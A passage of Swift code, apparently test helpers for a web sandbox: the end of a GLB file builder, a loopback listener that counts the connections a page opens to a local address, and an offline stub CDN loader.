        appendUInt32(2)
        appendUInt32(totalLength)
        appendUInt32(UInt32(jsonChunk.count))
        appendUInt32(0x4E4F_534A)
        glb.append(jsonChunk)
        appendUInt32(UInt32(binChunk.count))
        appendUInt32(0x004E_4942)
        glb.append(binChunk)
        return glb
    }
}

/// A listener on a local address (127.0.0.1 unless given) that counts the connections (TCP) or flows (UDP) a page opens to it.
private final class LoopbackListener: @unchecked Sendable {
    private let listener: NWListener
    private let lock = NSLock()
    private var connections = 0

    var connectionCount: Int { lock.withLock { connections } }

    init(parameters: NWParameters, host: NWEndpoint.Host = "127.0.0.1") throws {
        parameters.requiredLocalEndpoint = .hostPort(host: host, port: .any)
        listener = try NWListener(using: parameters)
        listener.newConnectionHandler = { [weak self] connection in
            self?.lock.withLock { self?.connections += 1 }
            connection.start(queue: .global())
        }
    }

    /// The bound port once listening, or nil if it never got there.
    func ready() async -> UInt16? {
        await withCheckedContinuation { continuation in
            let once = LockedArray<Bool>()
            listener.stateUpdateHandler = { [listener] state in
                switch state {
                case .ready, .failed, .cancelled:
                    guard once.snapshot.isEmpty else { return }
                    once.append(true)
                    continuation.resume(returning: state == .ready ? listener.port?.rawValue : nil)
                default:
                    break
                }
            }
            listener.start(queue: .global())
        }
    }

    func cancel() {
        listener.cancel()
    }
}

private final class LockedArray<Element: Sendable>: @unchecked Sendable {
    private let lock = NSLock()
    private var storage: [Element] = []

    func append(_ value: Element) {
        lock.withLock { storage.append(value) }
    }

    var snapshot: [Element] {
        lock.withLock { storage }
    }
}

private struct OfflineStubCDNLoader: SandboxWebCDNLoading {
    func cachedResponse(for validated: SandboxWebCDNPolicy.ValidatedURL) async -> SandboxWebCDNCachedResponse? {
        nil
    }

    func fetchAndCache(_ validated: SandboxWebCDNPolicy.ValidatedURL) async throws -> SandboxWebCDNCachedResponse {
        throw SandboxWebCDNFetchError.offline
    }
}
